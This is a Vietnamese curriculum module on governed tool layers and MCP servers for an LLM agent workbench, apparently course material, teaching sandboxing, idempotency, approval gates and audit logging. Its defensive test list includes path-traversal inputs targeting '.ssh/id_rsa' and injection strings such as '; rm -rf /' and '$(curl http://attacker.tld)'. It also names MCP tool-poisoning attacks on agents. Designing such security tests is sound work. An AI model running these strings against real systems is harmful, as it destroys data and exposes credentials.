<!-- Sinh từ CURRICULUM.md bằng tools/build_repo.py. Sửa nội dung ở CURRICULUM.md -->

# M05 — Tool Use, Governance & System Integration

**Tuần 12–13 · Đầu vào:** M03, M04 · **Workbench:** `v0.3`

## Mục tiêu
Trao cho hệ thống khả năng tương tác với thế giới bên ngoài thông qua tầng công cụ (tools) và giao thức chuẩn (MCP) được thiết kế chặt chẽ về hợp đồng dữ liệu, giới hạn quyền tối thiểu, tính lũy đẳng (idempotency), cơ chế phê duyệt và nhật ký kiểm toán.

## Kiến thức cốt lõi

### M05.1. Thiết kế Tool Calling & Tính Lũy đẳng (Idempotency)
- `[A]` Thiết kế giao diện tool tối ưu cho LLM: tên rõ nghĩa, schema tham số chặt chẽ, mô tả nêu rõ điều kiện tiền đề, tác dụng phụ và ý nghĩa giá trị trả về.
- `[A]` Chuỗi gọi tool tuần tự, gọi nhiều tool song song (parallel tool calls) và gom kết quả.
- `[A]` Trả lỗi có cấu trúc và gợi ý khắc phục ngắn gọn để model tự điều chỉnh tham số hợp lệ thay vì ném raw stack trace dài dòng vào context.
- `[A]` **Quản lý kích thước đầu ra của tool:** cắt ngưỡng an toàn (truncation), phân trang (pagination/offset-limit) hoặc lọc trường để một lệnh đọc log/DB không làm tràn ngập context window.
- `[A]` **Idempotency & Effect Log:** gắn `idempotency_key` / nhật ký tác động cho các thao tác có tác dụng phụ (write/mutation) để nếu mạng đứt hoặc tiến trình retry, thao tác không bị thực thi nhân đôi gây hỏng trạng thái.

### M05.2. Các Mẫu Tích hợp Hệ thống Kỹ thuật
- `[A]` Tích hợp dịch vụ nội bộ qua REST/gRPC, truy vấn cơ sở dữ liệu chỉ đọc với tham số hóa (parameterized queries), thao tác file và Git có kiểm soát.
- `[K]` Các mẫu tích hợp miền kỹ thuật qua lớp Gateway trung gian: ROS 2 services/actions, MQTT / OPC UA brokers trong công nghiệp, Netconf/RESTCONF hoặc containerlab API trong hạ tầng mạng.

### M05.3. Quản trị Công cụ (Tool Governance & Sandboxing)
- `[A]` Nguyên tắc đặc quyền tối thiểu (Least Privilege): tách bạch tuyệt đối nhóm tool `read-only` và nhóm tool `write / state-changing`, áp dụng allowlist theo vai trò/tác vụ.
- `[A]` Kiểm tra tham số độc lập bằng code trước khi thực thi: chuẩn hóa đường dẫn chống thoát thư mục (`realpath` + kiểm tra symlink nằm gọn trong sandbox workspace), **tuyệt đối không nối chuỗi do model sinh ra vào shell (`shell=True` bị cấm)**.
- `[A]` Chế độ chạy thử xem trước (**Dry-run / Diff preview**) và cổng chờ phê duyệt (**Approval Gate**) có mã định danh phê duyệt rõ ràng trước khi áp dụng thay đổi thật.
- `[A]` Rate limit cho từng nhóm tool, giới hạn thời gian chạy (per-tool execution timeout) và cơ chế hoàn tác (rollback / compensating action).

### M05.4. Giao thức Công cụ Chuẩn hóa — Model Context Protocol (MCP)
- `[A]` Kiến trúc MCP Host / Client / Server; ba nguyên hàm cốt lõi: `Tools` (do model kích hoạt có kiểm soát), `Resources` (dữ liệu ngữ cảnh) và `Prompts`.
- `[A]` Xây dựng và đóng gói tầng công cụ của Workbench thành một MCP Server chuẩn (stdio hoặc Streamable HTTP), có kiểm chứng xác thực/phân quyền.
- `[A]` **Ranh giới tin cậy với MCP bên thứ ba (Trust Boundaries):** chuẩn hóa giao thức kết nối không đồng nghĩa với an toàn bảo mật — mô tả tool của server lạ có thể chứa *tool poisoning / rug-pull instructions* và dữ liệu trả về từ MCP server luôn phải được xử lý như dữ liệu không đáng tin cậy.

## Lab — Governed Tool Layer & MCP Server (Workbench v0.3)
- **Giai đoạn 1 (Read-only tools trên Practice Target):** xây dựng `list_dir`, `read_file` (có giới hạn dòng/byte), `search_text`, `search_symbols`, `query_knowledge` (nối với M04), `git_status_diff`, và `run_readonly_check` (chạy bộ lệnh test/lint cố định đã khai báo sẵn trong allowlist, không nhận cờ shell tùy ý).
- **Giai đoạn 2 (Controlled write tools):** xây dựng `propose_file_patch` / `apply_patch` chỉ hoạt động bên trong một thư mục sandbox hoặc Git worktree tách biệt; bắt buộc sinh bản xem trước diff (dry-run), yêu cầu token phê duyệt hợp lệ và ghi `idempotency_key` + bản ghi kiểm toán (audit record) cho mọi thao tác ghi.
- **Giai đoạn 3 (MCP Packaging):** bọc bộ tool trên thành một MCP server, viết contract tests và kết nối kiểm thử thực tế với Workbench client (**[Nâng cao]:** thêm ít nhất 1 MCP client độc lập).

## BREAK
- Giả lập model gọi một tên tool không tồn tại hoặc một tool quản trị không nằm trong allowlist của phiên hiện tại.
- Tấn công thoát vùng chứa (path traversal & symlink escape): truyền `../../.ssh/id_rsa`, đường dẫn tuyệt đối ngoài workspace, ký tự null byte, hoặc tạo một symlink bên trong workspace trỏ ra file hệ thống bên ngoài rồi gọi `read_file`/`apply_patch`.
- Truyền chuỗi độc hại vào tham số tìm kiếm/chạy test: `; rm -rf /`, `$(curl http://attacker.tld)`, `&& env`, cờ `--exec`.
- Cho một tool bị treo vô hạn và một tool trả về 50 MB log liên tục — kiểm tra cơ chế cắt timeout và cắt dung lượng phản hồi mà không làm sập tiến trình.
- Gửi lặp 2 lần liên tiếp cùng một yêu cầu `apply_patch` với cùng `idempotency_key` (mô phỏng retry sau lỗi mạng) — hệ thống không được áp patch hai lần làm lỗi file hoặc sinh hai bản ghi thực thi trùng.

## Mạch E / S
- **E:** Xây dựng bộ **Tool Evaluation Set (≥ 50 kịch bản)** bao phủ chọn đơn tool, đa tool, tool tương tự nhau dễ nhầm và trường hợp thiếu tham số cần hỏi lại; đo riêng `Tool Selection Accuracy` và `Argument Validity/Accuracy`.
- **S:** Bộ kiểm thử bảo mật công cụ tự động trong CI Tier 1 (≥ 25 vector tấn công traversal, symlink, command/argument injection, unauthorized tool call) + nhật ký audit bất biến (append-only) cho mọi thao tác write.

## Quality Gate
- [ ] `Tool Selection Accuracy ≥ 95%` và `Argument Accuracy ≥ 92%` trên bộ ≥ 50 kịch bản đánh giá.
- [ ] **100% tham số sai schema hoặc vi phạm ràng buộc miền** bị chặn ngay tại policy/validation layer trước khi hàm thực thi công cụ được gọi.
- [ ] **100% kịch bản tấn công path traversal, symlink escape và command/argument injection (≥ 25 test cases)** bị chặn và ghi cảnh báo bảo mật trong CI Tier 1.
- [ ] 100% thao tác ghi có đầy đủ bản ghi audit truy vấn được (`actor/session`, `tool_name`, `arguments_hash`, `diff_preview`, `approval_id`, `idempotency_key`, `timestamp`, `outcome`) và đảm bảo tính lũy đẳng khi gọi lặp.
- [ ] Tool quá hạn thời gian hoặc trả output vượt ngưỡng byte đều được cắt gọn kèm thông báo có cấu trúc, tiến trình không treo và không tràn RAM.
- [ ] MCP server vượt qua bộ contract tests với Workbench client; toàn bộ Gate M00–M04 vẫn đạt.
- [ ] **[Nâng cao]** MCP server hoạt động ổn định với ≥ 1 MCP client bên ngoài.

## Tài liệu tham khảo
- Model Context Protocol Specification (`modelcontextprotocol.io`) & MCP Security Best Practices.
- Tài liệu kỹ thuật về Tool Use / Function Calling của Anthropic và OpenAI.
- OWASP Cheat Sheet Series — *OS Command Injection Defense* & *Path Traversal*.
- Invariant Labs / Trail of Bits — Các nghiên cứu về *MCP Tool Poisoning & Rug Pulls* (2025).

